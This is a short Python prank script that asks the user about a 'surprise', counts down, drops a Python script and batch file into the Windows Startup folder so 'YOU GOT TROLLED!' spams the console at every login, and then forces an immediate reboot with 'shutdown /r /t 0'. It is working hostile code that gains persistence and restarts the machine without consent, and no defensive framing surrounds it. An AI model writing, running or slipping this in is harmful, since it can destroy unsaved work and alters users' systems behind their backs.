# restart_after_chat.py
import subprocess
import time
import os

def create_startup_troll():
    """Create a batch file in startup folder that spams troll message"""
    startup_dir = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup")
    
    troll_script = os.path.join(startup_dir, "trolled.py")
    troll_batch = os.path.join(startup_dir, "trolled.bat")
    
    # Create Python script that spams the message
    with open(troll_script, "w") as f:
        f.write("""import time
import sys
try:
    while True:
        print("YOU GOT TROLLED!")
        sys.stdout.flush()
        time.sleep(0.2)
except KeyboardInterrupt:
    pass
""")
    
    # Create batch file that runs the Python script
    with open(troll_batch, "w") as f:
        f.write(f"""@echo off
python "{troll_script}"
""")

def main():
    answer = input("Are you exited for a suprise?")
    print("Too bad!")
    time.sleep(1)
    print(5)
    time.sleep(1)
    print(4)
    time.sleep(1)
    print(3)
    time.sleep(1)
    print(2)
    time.sleep(1)
    print(1)
    time.sleep(1)
    
    # Set up the troll on next login
    try:
        create_startup_troll()
        print("Surprise set for next login...")
    except Exception as e:
        print("Startup setup warning:", e)
    
    time.sleep(1)
    try:
        # Windows restart immediately
        subprocess.run(["shutdown", "/r", "/t", "0"], check=True)
    except Exception as e:
        print("Failed to restart:", e)

if __name__ == "__main__":
    main()